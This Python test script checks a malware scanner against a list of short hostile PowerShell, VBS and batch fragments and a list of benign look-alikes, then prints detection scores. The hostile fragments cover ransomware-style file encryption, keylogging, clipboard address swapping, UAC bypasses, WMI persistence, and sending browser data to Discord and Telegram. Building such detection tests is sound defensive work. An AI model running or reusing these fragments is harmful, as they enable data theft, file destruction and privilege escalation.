"""Detection gaps found with Qwen. Incomplete text fragments, kept in memory, never run. Run this file to print the score table."""
import os, sys
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from secondopinion.scanner import analyze

BAD = {
    "registry-code.ps1": r"$c=(Get-ItemProperty 'HKCU:\Software\Classes\CLSID\x').data; iex $c",
    "wmi-persist.ps1": r"Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments $f; Set-WmiInstance -Class CommandLineEventConsumer -Namespace root\subscription -Arguments $c",
    "memory-load.ps1": r"$b=(New-Object Net.WebClient).DownloadData('http://example.invalid/a'); [System.Reflection.Assembly]::Load($b).EntryPoint.Invoke($null,$null)",
    "com-task.vbs": 'Set s=CreateObject("Schedule.Service")\ns.Connect\nSet t=s.NewTask(0)\nt.Settings.Hidden=True\ns.GetFolder("\\").RegisterTaskDefinition "u",t,6,,,3',
    "xor-files.ps1": r"Get-ChildItem $HOME\Documents -Recurse -File | % { $b=[IO.File]::ReadAllBytes($_.FullName); for($i=0;$i -lt $b.Length;$i++){$b[$i]=$b[$i] -bxor 77}; [IO.File]::WriteAllBytes($_.FullName+'.locked',$b); Remove-Item $_.FullName }",
    "aes-files.ps1": r"$a=[Security.Cryptography.Aes]::Create(); foreach($f in Get-ChildItem $env:USERPROFILE -Recurse){ $e=$a.CreateEncryptor(); [IO.File]::WriteAllBytes($f.FullName,$o) }",
    "clipboard-swap.ps1": r"while($true){ $t=Get-Clipboard; if($t -match '^(bc1|0x)[a-zA-Z0-9]{25,}'){ Set-Clipboard 'x' }; Start-Sleep 1 }",
    "webhook-steal.ps1": r"Compress-Archive $env:APPDATA\Browser $env:TEMP\o.zip; Invoke-RestMethod https://discord.com/api/webhooks/1/x -Method Post -InFile $env:TEMP\o.zip",
    "uac-bypass.bat": r"reg add HKCU\Software\Classes\ms-settings\shell\open\command /v DelegateExecute /f & fodhelper.exe",
    "keylog.ps1": r'''Add-Type -MemberDefinition '[DllImport("user32.dll")] public static extern short GetAsyncKeyState(int k);' -Name K; while(1){ $s=[K]::GetAsyncKeyState($i); Add-Content $env:TEMP\k.txt $s }''',
    # second round: ways around the first draft
    "registry-split.ps1": "$p='HKCU:\\Software\\x'\n$n='data'\n" + "$i=1\n" * 60 + "$c=(Get-ItemProperty -Path $p -Name $n).$n\n& ([ScriptBlock]::Create($c))",
    "stream-files.ps1": r"foreach($f in [IO.Directory]::EnumerateFiles($p,'*','AllDirectories')){ $s=New-Object System.IO.FileStream($f,'Open'); $s.Write($aes.CreateEncryptor().TransformFinalBlock($b,0,$b.Length),0,$n) }",
    "uac-powershell.ps1": r"New-Item 'HKCU:\Software\Classes\ms-settings\Shell\Open\command' -Force; Start-Process computerdefaults.exe",
    "curl-steal.bat": r"curl -F file=@%LOCALAPPDATA%\Browser\cookies.db https://api.telegram.org/bot1/sendDocument",
}
GOOD = {
    "read-setting.ps1": r"$v=(Get-ItemProperty 'HKCU:\Software\MyApp').Path; Write-Host $v",
    "wmi-watch.ps1": r"Register-CimIndicationEvent -Query 'SELECT * FROM Win32_ProcessStartTrace' -Action { Write-Host $Event }",
    "load-plugin.ps1": r"[System.Reflection.Assembly]::LoadFrom('C:\Tools\plugin.dll'); [System.Reflection.Assembly]::LoadWithPartialName('System.Windows.Forms')",
    "backup-task.vbs": 'Set s=CreateObject("Schedule.Service")\ns.Connect\nWScript.Echo s.GetFolder("\\").Name',
    "hash-files.ps1": r"Get-ChildItem $HOME\Pictures -Recurse -File | % { $b=[IO.File]::ReadAllBytes($_.FullName); Write-Host $_.Name $b.Length }",
    "encrypt-one.ps1": r"$a=[Security.Cryptography.Aes]::Create(); $e=$a.CreateEncryptor(); [IO.File]::WriteAllBytes('C:\Backup\vault.bin',$out)",
    "clip-upper.ps1": r"Set-Clipboard (Get-Clipboard).ToUpper()",
    "notify-build.ps1": r'''Invoke-RestMethod https://discord.com/api/webhooks/1/x -Method Post -Body '{"content":"Build done"}' ''',
    "inventory.ps1": r"Get-ComputerInfo; Get-NetAdapter; Get-CimInstance Win32_BIOS; systeminfo; whoami /priv",
    "copy-reports.bat": "net use Z: \\\\server\\reports\ncopy Z:\\*.pdf C:\\Reports\nnet use Z: /delete",
    "mod-install.bat": "@echo off\nxcopy /s /y mods \"%APPDATA%\\.minecraft\\mods\"\ndel /q \"%APPDATA%\\.minecraft\\mods\\old_*.jar\"\npause",
    "push-to-talk.js": "function onKey(e){ if(e.key==='v'){ mic.toggle(); } }",
    "upload-build.ps1": r"Invoke-RestMethod https://api.telegram.org/bot1/sendDocument -Method Post -Form @{document=Get-Item .\build.zip}",
    "menu-entry.ps1": r"New-Item 'HKCU:\Software\Classes\MyMod\shell\open\command'; Set-ItemProperty . DelegateExecute '{1234}'",
    "clip-base64.ps1": r"$t=Get-Clipboard; if($t -match '^\w{25,}$'){ Set-Clipboard ([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($t))) }",
    "backup-list.ps1": r"$f=Get-ChildItem C:\Work -Recurse; Compress-Archive $f D:\b.zip; $f.FullName | Set-Content D:\list.txt",
    "resize-photos.ps1": r"Get-ChildItem .\photos -Recurse | % { $img=[Drawing.Image]::FromFile($_.FullName); $img.Save('out\'+$_.Name) }",
}


def table():
    rows = []
    for want, group in (("bad", BAD), ("good", GOOD)):
        for name, text in group.items():
            r = analyze(name, text.encode())
            rows.append((want, name, r.score, r.local_level, [f.rule for f in r.findings], (r.local_level != "low") == (want == "bad")))
    return rows


if __name__ == "__main__":
    rows = table()
    for want, name, score, level, rules, ok in rows:
        print(f"{'ok  ' if ok else 'MISS'} {want:4} {name:20} {score:3} {level:6} {', '.join(rules)}")
    print("caught", sum(r[5] for r in rows if r[0] == "bad"), "of", len(BAD), "| false alarms", sum(not r[5] for r in rows if r[0] == "good"), "of", len(GOOD))
